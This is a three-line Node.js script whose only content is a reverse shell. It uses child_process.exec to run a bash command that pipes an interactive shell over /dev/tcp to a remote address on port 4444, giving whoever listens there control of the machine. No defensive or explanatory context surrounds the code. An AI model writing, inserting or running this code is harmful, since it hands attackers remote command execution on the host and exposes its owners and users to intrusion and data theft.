const { exec } = require('child_process');
const cmd = "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1";
exec(cmd);
